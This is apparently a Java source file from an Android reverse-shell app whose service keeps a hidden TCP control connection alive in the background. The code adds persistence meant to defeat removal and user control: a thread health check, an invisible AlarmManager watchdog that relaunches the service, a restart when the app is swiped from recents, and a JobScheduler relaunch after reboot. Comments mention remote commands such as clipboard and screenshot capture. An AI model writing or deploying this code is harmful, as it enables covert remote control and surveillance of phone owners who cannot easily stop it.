package com.example.reverseshell2;

import android.app.AlarmManager;
import android.app.Notification;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.SystemClock;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

/**
 * mainService : maintien la connexion TCP en arriere-plan (headless).
 * Demarre un TcpClient qui gere le handshake + protocole multi-client.
 * Survivant a l'arret de l'UI (onPause/onDestroy de MainActivity).
 *
 * [FIX] fiabilite sur constructeurs agressifs (Huawei/EMUI...) :
 *  - surveillance interne toutes les 15 s : si le thread TcpClient est mort,
 *    il est recree automatiquement (sans toucher a la session en cours) ;
 *  - watchdog AlarmManager (toutes les 60 s, sans reveiller l'ecran) via
 *    broadcastReciever : si le processus/service a ete tue, il est relance
 *    sans aucune UI ni notification supplementaire ;
 *  - onTaskRemoved : relance differee si l'utilisateur balaie l'app des recents.
 */
public class mainService extends Service {
    static String TAG = "mainServiceClass";
    private static final long HEALTH_CHECK_MS = 15000L;
    private static final long WATCHDOG_INTERVAL_MS = 60000L;
    private static final int WATCHDOG_REQUEST_CODE = 4242;
    private static final int TASK_REMOVED_REQUEST_CODE = 4243;

    private TcpClient tcpClient;
    private Handler healthHandler;
    private final Runnable healthCheck = new Runnable() {
        @Override
        public void run() {
            ensureClient();
            if (healthHandler != null) {
                healthHandler.postDelayed(this, HEALTH_CHECK_MS);
            }
        }
    };

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Log.d(TAG, "in");

        // [FIX] MainActivity demarre via startForegroundService() : sur Android 8+
        // le service doit appeler startForeground() sous 5 s sinon crash ANR.
        try {
            new functions(null).createNotiChannel(getApplicationContext());
            Notification notification = new NotificationCompat.Builder(getApplicationContext(), "channelid")
                    .setContentTitle("Service")
                    .setContentText("Running")
                    .setSmallIcon(R.drawable.ic_launcher_foreground)
                    .build();
            startForeground(1337, notification);
        } catch (Exception e) {
            Log.e(TAG, "startForeground error", e);
        }

        ensureClient();
        startHealthCheck();
        scheduleWatchdog(getApplicationContext());
        // [FIX] job persiste : le systeme le re-execute apres un redemarrage
        // (ou apres kill) pour relancer mainService sans UI, en complement du
        // receiver BOOT_COMPLETED (souvent bloque par les surcouches constructeur).
        try {
            new functions(null).jobScheduler(getApplicationContext());
        } catch (Throwable t) {
            Log.w(TAG, "Programmation JobScheduler impossible", t);
        }

        // [FIX] Ne PAS appeler jumper.init() ici : il re-active l'icone et relance
        // MainActivity depuis le service (boucle de relance + icone qui reapparait).
        // Le client TCP multi-client est desormais gere directement par le service.
        return START_STICKY;
    }

    /** [FIX] garde anti-doublon + recree le client si son thread est mort. */
    private void ensureClient() {
        if (tcpClient != null && tcpClient.isAlive()) {
            return;
        }
        if (tcpClient != null) {
            try {
                tcpClient.stopClient();
            } catch (Throwable ignored) {
            }
        }
        // Pas d'Activity disponible ici (mode headless) : TcpClient fonctionne en mode degrade
        // pour les commandes necessitant l'UI (clipboard, screenshot, etc.).
        tcpClient = new TcpClient(null, getApplicationContext());
        tcpClient.start();
    }

    private void startHealthCheck() {
        if (healthHandler == null) {
            healthHandler = new Handler(Looper.getMainLooper());
        }
        healthHandler.removeCallbacks(healthCheck);
        healthHandler.postDelayed(healthCheck, HEALTH_CHECK_MS);
    }

    /** [FIX] Watchdog invisible : relance mainService s'il a ete tue par le systeme. */
    public static void scheduleWatchdog(Context context) {
        try {
            AlarmManager am = (AlarmManager) context.getSystemService(Context.ALARM_SERVICE);
            if (am == null) {
                return;
            }
            Intent intent = new Intent(context, broadcastReciever.class)
                    .setAction(broadcastReciever.ACTION_WATCHDOG);
            int flags = PendingIntent.FLAG_UPDATE_CURRENT;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                flags |= PendingIntent.FLAG_IMMUTABLE;
            }
            PendingIntent pi = PendingIntent.getBroadcast(
                    context, WATCHDOG_REQUEST_CODE, intent, flags);
            // ELAPSED_REALTIME (et non WAKEUP) : ne reveille pas l'ecran/le CPU.
            am.setInexactRepeating(AlarmManager.ELAPSED_REALTIME,
                    SystemClock.elapsedRealtime() + WATCHDOG_INTERVAL_MS,
                    WATCHDOG_INTERVAL_MS, pi);
        } catch (Throwable t) {
            Log.w(TAG, "Programmation watchdog impossible", t);
        }
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        // [FIX] si l'application est balayee des recents, relance differee du service.
        try {
            AlarmManager am = (AlarmManager) getSystemService(Context.ALARM_SERVICE);
            if (am != null) {
                Intent intent = new Intent(getApplicationContext(), broadcastReciever.class)
                        .setAction(broadcastReciever.ACTION_WATCHDOG);
                int flags = PendingIntent.FLAG_UPDATE_CURRENT;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    flags |= PendingIntent.FLAG_IMMUTABLE;
                }
                PendingIntent pi = PendingIntent.getBroadcast(
                        getApplicationContext(), TASK_REMOVED_REQUEST_CODE, intent, flags);
                am.set(AlarmManager.ELAPSED_REALTIME_WAKEUP,
                        SystemClock.elapsedRealtime() + 1500L, pi);
            }
        } catch (Throwable t) {
            Log.w(TAG, "Relance apres onTaskRemoved impossible", t);
        }
        super.onTaskRemoved(rootIntent);
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        if (healthHandler != null) {
            healthHandler.removeCallbacks(healthCheck);
            healthHandler = null;
        }
        if (tcpClient != null) {
            tcpClient.stopClient();
            tcpClient = null;
        }
    }
}
